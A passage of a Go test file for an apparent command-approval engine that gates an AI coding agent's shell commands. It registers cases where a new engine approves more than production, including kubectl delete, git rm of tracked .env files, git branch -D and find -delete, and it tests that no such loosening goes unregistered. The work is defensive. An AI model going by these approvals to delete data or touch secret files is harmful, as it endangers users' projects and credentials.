			"(effectgraph/build.go) instead classifies by the PARSER'S OWN fact, " +
			"hooktypes.Redirection.LiveExpansion — set by cmdparse's shell AST walk " +
			"(wordHasLiveExpansion), which sees that the target word is single-quoted and contains " +
			"no live expansion — so Dynamic=false and the target is evaluated as the static path " +
			"`$literal` against the read-write project root: Approve. The spike is the more precise " +
			"engine here: LiveExpansion is exactly the AST-level check slice 3c added " +
			"(commit 37b3561d) to retire this same `$`/backtick substring heuristic from the " +
			"spike's OWN redirect handling; production's engine.go still carries the heuristic " +
			"slice 3c only removed from the spike side.",
	},
	"kubectl_dev_apply": {
		Class: "looser-than-abstain",
		Cause: "production's internal/rules/kubectl.go has NO per-context configuration for a " +
			"MUTATING verb at all (only the exec family has ExecReadOnlyClusters/" +
			"ExecMutableClusters, configrules.KubectlConfig — see classifyExecTarget); every " +
			"other mutating operation (apply, delete, ...) unconditionally hits r.refuse(\"kubectl: " +
			"modifying kubectl command (defer)\") in Rule.Evaluate regardless of --context, and " +
			"this harness's live engine (buildLiveEngine) constructs the rule with a ZERO " +
			"KubectlConfig, so there is no live configuration path that could ever turn `apply` " +
			"into an Approve for any --context value. The spike's KubeContextPolicy " +
			"(effectpolicy/policy.go) implements EXACTLY the operator's ruling (Phillip, " +
			"2026-09-07, tc-vn5z: kubectl should vary per context, a dev cluster allowing most " +
			"anything) as genuinely NEW configurable behavior production has no equivalent of — " +
			"not a gap in an existing production rule, a capability production's kubectl rule " +
			"does not have a knob for at all.",
	},
	"kubectl_dev_delete": {
		Class: "looser-than-abstain",
		Cause: "same root cause as kubectl_dev_apply: `delete` is likewise an ordinary mutating " +
			"verb with no per-context configuration path in production's kubectl.go, so it " +
			"refuses (NoOpinion) unconditionally regardless of --context; the spike's per-context " +
			"operator configuration is new behavior, not a production gap.",
	},
	"kubectl_prod_apply_dry_run_client": {
		Class: "looser-than-abstain",
		Cause: "same root cause as kubectl_dev_apply, plus: production's kubectl.go has NO " +
			"awareness of --dry-run at all (extractOperation/baseValueFlags never inspect it), so " +
			"`apply --dry-run=client` refuses identically to a real `apply` — the spike's " +
			"DryRun-as-read treatment (slice 3w's precedent, extended here) is additional new " +
			"behavior layered on top of the same new per-context configuration.",
	},
	"kubectl_dev_apply_nix_store": {
		Class: "looser-than-abstain",
		Cause: "same root cause as kubectl_dev_apply: production's kubectl.go classifies `apply` " +
			"as a mutating verb and refuses regardless of --context OR the -f operand's path, so " +
			"it never even reaches the question of whether /nix/store is readable; the spike " +
			"reads that operand only after KubeContextPolicy has already permitted the mutation " +
			"class for \"dev\" — the same new per-context configuration, not a production gap in " +
			"path handling.",
	},
	// git_rm_dotenv_tracked / git_mv_dotenv_tracked (tc-8og1 item 2, slice
	// 3af): 3ab's corpus root-cause found `git rm <path>/.env` Rejecting
	// because gitRmSchema models every positional PathModify, not
	// PathDelete (tc-z806 ruling: "git rm can be consider the same as edit
	// because the value can be retrieved from the git history"), and
	// NoWriteToSecretPath (policy.go) Forbade a WellKnownSecret write
	// unconditionally regardless of access class. This slice's fix extends
	// deletable.NonSecret's tracked-and-not-gitignored declaration (slice
	// 3z, already applied to reads) to the ONE write access class the
	// tc-z806 ruling itself calls history-recoverable: AccessModify. Both
	// rows here have their source (and, for the mv case, destination)
	// declared TRACKED and not gitignored by the fixture's fake git-tracked
	// probe (golden_test.go's trackedenv/.env), so the write is no longer
	// Forbidden and the leaf falls through to an ordinary Permitted
	// zone-based write verdict — Approve overall. Production has NO
	// analogous tracked-content relaxation on the write side at all (its
	// secrets.go rule Forbids/Asks a well-known secret path unconditionally
	// regardless of git status), so live stays ask/secrets while the spike
	// now Approves: looser-than-reject, registered rather than hidden. The
	// untracked siblings (git_rm_dotenv_gitignored, git_mv_dotenv_gitignored)
	// are deliberately UNCHANGED (spike-stricter, no register entry needed)
	// — see NoWriteToSecretPath's "AccessModify carve-out" doc comment for
	// why the untracked branch was not also loosened to Unknown.
	"git_rm_dotenv_tracked": {
		Class: "looser-than-reject",
		Cause: "tc-8og1 item 2 (slice 3af): a TRACKED, not-gitignored `.env` git-rm'd is now " +
			"Approved because NoWriteToSecretPath's classifiedSecretWrite consults " +
			"deletable.NonSecret for a WellKnownSecret AccessModify effect (mirroring the " +
			"read-side relaxation slice 3z already applies) and the fixture declares " +
			"trackedenv/.env tracked; production's secrets.go has no write-side tracked-content " +
			"relaxation at all, so it stays ask/secrets regardless of git status.",
	},
	"git_mv_dotenv_tracked": {
		Class: "looser-than-reject",
		Cause: "same root cause as git_rm_dotenv_tracked: gitMvSchema models both the source " +
			"and destination positional as PathModify, and the fixture declares both " +
			"trackedenv/.env and trackedenv/.env.bak tracked, so neither positional's " +
			"WellKnownSecret match is Forbidden any more; production has no equivalent " +
			"relaxation and stays ask/secrets.",
	},
	// treefmt_bare / treefmt_readme / treefmt_init / treefmt_stdin (slice
	// 3ah, tc-8og1 item 3 sub-slice 2): production has NO rule anywhere in
	// setup.RuleChain that recognises the basename "treefmt" (grepped
	// internal/rules/ and internal/setup* — no match), so every treefmt
	// invocation reaches chain exhaustion (NoOpinion) in production today,
	// regardless of what it touches. The spike's new treefmtSchema
	// (registry_breadth.go) resolves these four invocations to ordinary
	// PathModify/PathCreate effects against writable, non-secret zones in
	// the fixture (the whole-tree implicit rewrite, an explicit tracked
	// operand, --init's treefmt.toml create, and --stdin's no-op-on-disk
	// filename hint respectively), which NoWriteToReadOnlyPath/
	// NoWriteToSecretPath/DeleteAccess all Permit — Evaluate folds that to
	// Approve. This is the SAME shape as the go-family's own looser rows
	// (slice 3x): the spike is more permissive here only because it
	// genuinely MODELS the tool where production has no opinion at all, not
	// because any policy was loosened.
	// pg2-xu7sz (operator ruling, Phillip, 2026-10-05): `git branch -D` approves
	// for ANY branch in the new engine. The live engine's git rule still refuses
	// -D (it is a spike-side policy change gated by the P15 report at
	// testdata/p15/pb-held-forms.md; the A/B cutover applies it to production).
	"git_branch_force_delete_approves": {
		Class: "looser-than-abstain",
		Cause: "operator ruling pg2-xu7sz (Phillip, 2026-10-05): git branch -D approves for ANY " +
			"branch; production's git rule (internal/rules/git) still refuses the force delete " +
			"(NoOpinion) until the new engine is cut over. Approve-reachability report: " +
			"testdata/p15/pb-held-forms.md.",
	},
	"git_branch_force_delete_main_approves": {
		Class: "looser-than-abstain",
		Cause: "same root cause as git_branch_force_delete_approves: the operator chose \"any " +
			"branch\", not drain/*-only, so even the primary branch name approves (git itself " +
			"refuses to delete the checked-out branch).",
	},
	"treefmt_bare": {
		Class: "looser-than-abstain",
		Cause: "no production rule recognises \"treefmt\"; the spike's implicit whole-tree " +
			"PathModify of \".\" resolves to a plain writable-zone write and Approves.",
	},
	"treefmt_readme": {
		Class: "looser-than-abstain",
		Cause: "no production rule recognises \"treefmt\"; the spike's PathModify of the " +
			"tracked, non-secret README.md operand resolves to a plain writable-zone write " +
			"and Approves.",
	},
	"treefmt_init": {
		Class: "looser-than-abstain",
		Cause: "no production rule recognises \"treefmt\"; --init's implicit PathCreate of " +
			"treefmt.toml in the CWD resolves to a plain writable-zone create and Approves.",
	},
	"treefmt_stdin": {
		Class: "looser-than-abstain",
		Cause: "no production rule recognises \"treefmt\"; --stdin's RestOverride turns the " +
			"positional into an inert filename hint (Literal, no path effect at all), so there " +
			"is nothing for any path policy to judge and the node is vacuously Approved.",
	},
	// just_bare / just_build_declared_confirmed / just_trailing_args_opaque_declared /
	// npm_run_build_declared_confirmed / npm_run_bare / devbox_run_build_declared_confirmed
	// (slice 3aj, tc-8og1 item 3 sub-slice 4): production's own buildtools
	// rule DELIBERATELY EXCLUDES "just" from baseApprovedTools ("a recipe
	// dispatcher's behavior is defined per-repo" — internal/rules/
	// buildtools/buildtools.go's own comment, TestBuildtools_EmptyConfig_
	// JustAbstains) and grants it nothing under an EMPTY consumer
	// verbScopedApprovals config (this harness's live engine, buildLiveEngine,
	// carries no consumer config) — the same is true for "npm"/"devbox":
	// safecmds' own hasSubcommands table lists "npm" only for its
	// help-request detector, never as an approved write command, and
	// buildtools.go's baseApprovedTools has neither "npm" nor "devbox" —
	// so every one of these six commands reaches chain exhaustion
	// (NoOpinion) in production today, empirically confirmed by this row's
	// own "live=noopinion" column, regardless of what it touches. The
	// spike's new justSchema/npmRunSchema/devboxRunSchema (interpretVerbDispatch,
	// slice 3aj) resolve these six invocations to a Permitted EffectExec —
	// judgeBuildToolVerb (slice 3ai) approves ONLY because BOTH an operator
	// BuildToolVerbs declaration AND deletable.DiscoveredVerbs (slice 3ag)
	// independently confirm the verb, or (just_bare/npm_run_bare) there is
	// no effect at all to judge (a bare listing) — which
	// Evaluate folds to Approve. This is the SAME shape as the go-family's
	// own looser rows (slice 3x) and treefmt's (slice 3ah): the spike is
	// more permissive here only because it genuinely MODELS the tool where
	// production has no opinion at all (or, for "just", deliberately
	// declines to have one absent consumer config), not because any policy
	// was loosened.
	"just_bare": {
		Class: "looser-than-abstain",
		Cause: "production's buildtools rule deliberately excludes \"just\" absent consumer " +
			"config, so it reaches chain exhaustion (NoOpinion); the spike's bare-invocation " +
			"fallback (justSchema's own top-level Stdout: StdoutMetadata) emits no effect at " +
			"all — nothing to judge, vacuously Approved.",
	},
	"just_build_declared_confirmed": {
		Class: "looser-than-abstain",
		Cause: "production's buildtools rule deliberately excludes \"just\" absent consumer " +
			"config (TestBuildtools_EmptyConfig_JustAbstains), reaching NoOpinion; the spike " +
			"Permits only because BOTH an operator BuildToolVerbs declaration AND " +
			"deletable.DiscoveredVerbs independently confirm the \"build\" recipe in the " +
			"fixture's own justfile (Q3's ruling) — production has no equivalent mechanism " +
			"under an empty config.",
	},
	"just_trailing_args_opaque_declared": {
		Class: "looser-than-abstain",
		Cause: "same root cause as just_build_declared_confirmed — the trailing --prod token " +
			"is opaque to interpretVerbDispatch (per its own contract) and does not change the " +
			"verdict.",
	},
	"npm_run_build_declared_confirmed": {
		Class: "looser-than-abstain",
		Cause: "production's safecmds rule lists \"npm\" only for help-request detection " +
			"(hasSubcommands), never as an approved write command, and buildtools.go's " +
			"baseApprovedTools has no \"npm\" entry — chain exhaustion, NoOpinion. The spike " +
			"Permits only because BOTH an operator BuildToolVerbs declaration AND " +
			"deletable.DiscoveredVerbs independently confirm the \"build\" script in the " +
			"fixture's own package.json.",
	},
	"npm_run_bare": {
		Class: "looser-than-abstain",
		Cause: "same production gap as npm_run_build_declared_confirmed; `npm run` alone lists " +
			"scripts (npmRunSchema's own bare-invocation fallback) — no effect at all to judge, " +
			"vacuously Approved.",
	},
	"devbox_run_build_declared_confirmed": {
		Class: "looser-than-abstain",
		Cause: "production's buildtools.go has no \"devbox\" entry in baseApprovedTools (only " +
			"in allowedFlags, its per-tool FLAG table, not the approval gate) and grants it " +
			"nothing under an empty consumer verbScopedApprovals config — chain exhaustion, " +
			"NoOpinion. The spike Permits only because BOTH an operator BuildToolVerbs " +
			"declaration AND deletable.DiscoveredVerbs independently confirm the \"build\" " +
			"script in the fixture's own devbox.json (devboxRunSchema is NOT verified live — " +
			"devbox is not installed on this host, see its own doc comment).",
	},
	// nix_run_bare_declared / nix_run_dot_declared / nix_run_dot_attr_declared /
	// nix_run_trailing_args_opaque_declared (slice 3ak, tc-8og1 item 3
	// sub-slice 5, the FINAL sub-slice of the build-tool family design):
	// production's own internal/rules/nix/nix.go DELIBERATELY EXCLUDES
	// "run" from its nixApproved map — its own code comment states why:
	// "'nix run' executes an arbitrary flake package with no safe inner
	// command to evaluate. Returning Abstain defers to Claude Code's
	// built-in permission prompt." In practice evaluateNix returns
	// NotApplicable for "run" (falls through nixApproved's lookup) rather
	// than an explicit Abstain, letting RuleChain continue; no other
	// production rule recognises "nix run ..." at all, so every one of
	// these four reaches chain exhaustion (NoOpinion), empirically
	// confirmed by this row's own "live=noopinion" column. The spike
	// Permits ONLY when BOTH an operator explicitly declares this EXACT
	// installable string vetted under evalcontract.
	// VerbClassInstallableReference AND effectpolicy's own classifier
	// (isLocalFlakeInstallable) confirms it is a LOCAL flake reference
	// (never a remote/registry-resolved one, even when declared — see
	// nix_run_remote_declared_still_abstains, registered separately below
	// as both-undecided, NOT looser, since it still abstains) — a
	// narrower, more deliberate condition than production's blanket
	// refusal to ever approve "nix run", not a loosening of any existing
	// policy. This is the SAME shape as every prior build-tool-family
	// looser row (slices 3ah/3aj): the spike is more permissive here only
	// because it genuinely MODELS a case production has no opinion on,
	// gated behind an explicit operator opt-in production has no
	// equivalent mechanism for at all.
	"nix_run_bare_declared": {
		Class: "looser-than-abstain",
		Cause: "production's nix rule deliberately excludes \"run\" from nixApproved, reaching " +
			"NoOpinion. The spike Permits only because the operator explicitly declared the " +
			"implicit default installable \".\" vetted under VerbClassInstallableReference, and " +
			"effectpolicy's own classifier confirms \".\" is local.",
	},
	"nix_run_dot_declared": {
		Class: "looser-than-abstain",
		Cause: "same root cause as nix_run_bare_declared — this is the explicit spelling of the " +
			"same installable.",
	},
	"nix_run_dot_attr_declared": {
		Class: "looser-than-abstain",
		Cause: "same root cause as nix_run_bare_declared, for the local attrpath selector " +
			"\".#build\" instead of the bare default installable.",
	},
	"nix_run_trailing_args_opaque_declared": {
		Class: "looser-than-abstain",
		Cause: "same root cause as nix_run_dot_attr_declared — the trailing `-- --verbose` " +
			"tokens are opaque to interpretVerbDispatch (per its own contract) and do not " +
			"change the verdict.",
	},
	// ssh_var_log_vetted_categorized_read_only / scp_var_log_vetted_categorized_read_only
	// (slice 3ao, tc-8og1 item 4a; tc-hjtb): the operator's own vetted-host
	// worked example — "ssh host <read of a categorized read-only path> can
	// Approve" (tc-dpfl). Root-caused in PRODUCTION: internal/rules/ssh/
	// ssh.go's Rule is a config-driven mechanism that Abstains (returns
	// notApplicable, ErrNotApplicable) on EVERY command when its injected
	// configrules.SshConfig is the zero value (New's own doc comment: "an
	// empty config makes the rule Abstain on every command"). This harness's
	// buildLiveEngine fixture (agreement_integration_test.go) writes ONLY
	// liveCurlConfig (`{"curl":{...}}`) to the fixture HOME's rules.json —
	// no `ssh` block at all — so setup.NewEngineForCWD constructs the ssh
	// rule with a ZERO SshConfig, r.configured is false, and the rule falls
	// through unconditionally for this exact command, exactly as it does
	// for every OTHER ssh/scp golden in this table (all of which also read
	// live=noopinion). Even a NON-zero SshConfig would not help here:
	// production's read-only classification (evaluateSSH) allowlists the
	// remote COMMAND NAME (ReadonlyCommands/ReadonlySubcommands), not the
	// PATH it reads — it has no per-host, per-path categorization mechanism
	// at all, so there is no live equivalent of PolicyContext.RemotePaths
	// to configure even in principle. The spike Approves only because it
	// independently combines two ruled, spike-only mechanisms:
	// NetworkAccess.Judge's new ssh/scp-only vetted-connection Permit (this
	// slice, tc-hjtb Q1, ruled verbatim "ssh/scp only — add a
	// producer-distinguishing field") and PolicyContext.RemotePaths'
	// pre-existing per-host categorized-path Permit (slice 3aa/3am, tc-vn5z
	// item 4) — both genuinely NEW spike capabilities, not a gap in an
	// existing production rule (the same class of finding
	// kubectl_dev_apply's own entry above records for KubeContextPolicy).
	// scp's row shares the identical cause (its LOCAL destination write,
	// ./syslog, is an ordinary non-secret CWD write contributing no
	// independent cap).
	"ssh_var_log_vetted_categorized_read_only": {
		Class: "looser-than-abstain",
		Cause: "production's ssh rule (internal/rules/ssh/ssh.go) Abstains unconditionally " +
			"when its injected SshConfig is zero-valued (New's own doc comment), and this " +
			"harness's buildLiveEngine fixture writes only a `curl` rules.json block, no " +
			"`ssh` block — so the rule falls through to NoOpinion for this exact command, same " +
			"as every other ssh/scp golden here. Even configured, production's read-only " +
			"classification allowlists the remote COMMAND NAME, not a per-host PATH category — " +
			"it has no equivalent of PolicyContext.RemotePaths at all. The spike Approves only " +
			"by combining two ruled, spike-only mechanisms: NetworkAccess.Judge's new " +
			"ssh/scp-only vetted-connection Permit (this slice, tc-hjtb Q1) and RemotePaths' " +
			"pre-existing per-host categorized-path Permit (slice 3aa, tc-vn5z item 4) — new " +
			"spike capability, not an existing-rule gap.",
	},
	"scp_var_log_vetted_categorized_read_only": {
		Class: "looser-than-abstain",
		Cause: "same root cause as ssh_var_log_vetted_categorized_read_only — production's ssh " +
			"rule (which also governs scp) is unconfigured in this fixture (zero SshConfig) and " +
			"falls through to NoOpinion, and even configured has no per-host path-category " +
			"mechanism to match RemotePaths against. The spike Approves only by combining the " +
			"same two ruled, spike-only mechanisms (NetworkAccess.Judge's ssh/scp-only " +
			"vetted-connection Permit, tc-hjtb Q1/Q2, plus RemotePaths' categorized read-only " +
			"entry). scp's LOCAL destination write (./syslog) is an ordinary non-secret CWD " +
			"write and contributes no independent cap.",
	},
	// find_delete_build (tc-zo10s): production's safecmds `find` branch now
	// refuses (defers to claude-code) ANY find invocation carrying a
	// findDangerousFlags member — -delete included — the MOMENT the flag is
	// present, independent of what it would actually delete (the same
	// presence-alone disqualification grep/rg's GrepExecFlag already applies
	// to an opaque -exec/--pre payload, generalized to find's whole
	// mutate/run/write-list predicate vocabulary). That is a deliberate
	// coarse simplification: find's own grammar makes computing exactly what
	// a bare `-delete` (no preceding `-name`/`-type` test) reaches under a
	// walk require evaluating the whole boolean expression, which production
	// does not attempt — so it defers unconditionally instead.
	//
	// The spike's findInterpreter (slice 3q, predating this row and unchanged
	// by it — see interpreter_find.go's delete()/golden_test.go's slice 3q
	// comment) models `-delete` precisely instead: it emits a PathDelete of
	// each starting point and judges it through the SAME DeleteAccess ladder
	// `rm` uses (writable-not-deletable abstains, gitignored/declared-build
	// approves, read-only/reject zones reject — tc-z806's operator-ruled
	// delete model). In this fixture "build" is a gitignored build
	// directory, so DeleteAccess correctly Approves deleting it — identical
	// to what `rm -rf build` already Approves (rm_rf_build_gitignored). The
	// sibling rows find_delete_log_dot (Abstain: "." is writable but not
	// deletable) and find_delete_nix_store (Reject: read-only zone) exercise
	// the same ladder and now classify both-undecided/spike-stricter, not
	// looser — only this ROW, where DeleteAccess's precise answer happens to
	// be Approve, exposes the gap against production's coarser refuse.
	//
	// Per jq_args's and gofmt_w_readme's precedent: the spike is the more
	// precise engine here, and this is a production-side simplification (not
	// a spike defect) — production could in principle special-case a bare
	// `-delete` with no preceding test as "deletes exactly its starting
	// points" and hand it to the same DeleteAccess-shaped judgment, but that
	// is a production-side widening for a future slice, not a reason to
	// regress the spike's already-tested, rm-equivalent -delete model here.
	"find_delete_build": {
		Class: "looser-than-abstain",
		Cause: "production's safecmds find branch refuses on findDangerousFlags presence alone " +
			"(deliberately not evaluating what -delete would actually reach), so `find build " +
			"-delete` reaches NoOpinion. The spike's findInterpreter (slice 3q, unchanged by " +
			"tc-zo10s) instead judges the PathDelete of each starting point through the same " +
			"DeleteAccess ladder rm uses, and \"build\" is a gitignored build directory, so it " +
			"correctly Approves — identical to rm_rf_build_gitignored. The spike is the more " +
			"precise engine here (same family as jq_args/gofmt_w_readme); production's blanket " +
			"refusal is a deliberate coarse simplification, not a defect this row should mask.",
	},
}

// TestAgreement drives every case in goldenAgreementCases and
// extraAgreementCases through both engines under the SAME fixture, checks
// the one safety property that decides whether this architecture could carry
// the load in production (no unregistered looser-than-reject or
// looser-than-abstain row — the spike must never silently approve something
// the live engine would not, whether live decisively said no/ask or merely
// had no opinion), and reports the full classified table via t.Log and a
// committed golden file (testdata/agreement.txt).
//
// Every OTHER class (agree, spike-stricter, spike-underinformed,
// both-undecided) is reported, never asserted against — see classify's doc
// comment for why each is safe to observe without failing the build.
func TestAgreement(t *testing.T) {
	root, home := fixture(t)
	reg := cmddesc.DefaultRegistry()
	live := buildLiveEngine(t, root, home)

	cases := make([]agreementCase, 0, len(goldenAgreementCases)+len(extraAgreementCases))
	cases = append(cases, goldenAgreementCases...)
	cases = append(cases, extraAgreementCases...)

	type row struct {
		name, command, liveCol, spikeCol, class, spikeReason string
	}
	rows := make([]row, 0, len(cases))
	counts := map[string]int{}
	var looserRows []row
	// liveApproveSpikeNot collects the cases where live Approves and the spike does
	// not (class spike-stricter): the over-approval direction knownLiveLooser tracks.
	var liveApproveSpikeNot []string

	for _, tc := range cases {
		spikeResp := Evaluate(evalcontract.Request{
			Command: tc.command, CWD: root, ProjectRoot: root, VettedHosts: tc.vetted,
			// goldenRemoteLifecycle (golden_test.go, slice 3u) is read by
			// case NAME here too, so a golden case's configured-Reject
			// request (bd_dolt_*_reject_configured) is exercised
			// identically in both harnesses without a second field on
			// agreementCase to keep in sync. goldenKubeContexts (slice 3y)
			// is the same pattern for kubectl's per-context configuration.
			RemoteLifecycle: goldenRemoteLifecycle[tc.name],
			KubeContexts:    goldenKubeContexts[tc.name],
			RemotePaths:     goldenRemotePaths[tc.name],
			BuildToolVerbs:  goldenBuildToolVerbs[tc.name],
		}, reg, DefaultPolicies(), DefaultGraphPolicies())
		liveResult := evaluateLive(live, root, tc.command)

		liveCol := liveLabel(liveResult.Decision)
		if liveResult.Module != "" {
			liveCol += "/" + liveResult.Module
		}
		class := classify(liveResult.Decision, spikeResp.Decision)
		counts[class]++
		if class == "spike-stricter" && liveResult.Decision == hookio.Approve {
			liveApproveSpikeNot = append(liveApproveSpikeNot, tc.name)
		}

		r := row{
			name:        tc.name,
			command:     tc.command,
			liveCol:     liveCol,
			spikeCol:    spikeResp.Decision.String(),
			class:       class,
			spikeReason: spikeResp.Reason,
		}
		rows = append(rows, r)
		if class == "looser-than-reject" || class == "looser-than-abstain" {
			if entry, known := knownSpikeLooser[tc.name]; known {
				if entry.Class != class {
					t.Errorf("STALE register entry: case %s: command %q: knownSpikeLooser records class %q but the harness now observes %q — re-investigate and re-register under the observed class",
						tc.name, tc.command, entry.Class, class)
					looserRows = append(looserRows, r)
				} else {
					t.Logf("KNOWN %s (tracked, not failed): case %s: command %q: %s", class, tc.name, tc.command, entry.Cause)
				}
			} else {
				looserRows = append(looserRows, r)
			}
		}
	}

	var buf bytes.Buffer
	tw := tabwriter.NewWriter(&buf, 2, 4, 2, ' ', 0)
	fmt.Fprintln(tw, "case\tcommand\tlive\tspike\tclass\tspike_reason")
	for _, r := range rows {
		fmt.Fprintf(tw, "%s\t%s\t%s\t%s\t%s\t%s\n", r.name, r.command, r.liveCol, r.spikeCol, r.class, r.spikeReason)
	}
	if err := tw.Flush(); err != nil {
		t.Fatal(err)
	}
	table := normalize(buf.String(), root, home)

	t.Log("\n" + table)
	compareGolden(t, filepath.Join("testdata", "agreement.txt"), table)

	t.Logf("agreement class counts: %v (total %d)", counts, len(rows))

	// The other direction (live approves, spike does not) is ratcheted by the
	// register in live_looser_register_test.go: a new row or a fixed row fails.
	for _, p := range checkLiveLooserRegister(knownLiveLooser, liveApproveSpikeNot) {
		t.Error(p)
	}

	for _, r := range looserRows {
		t.Errorf("SAFETY VIOLATION (%s): case %s: command %q: live=%s spike=%s reason=%q — the spike silently approved something the live engine would not",
			r.class, r.name, r.command, r.liveCol, r.spikeCol, r.spikeReason)
	}
}
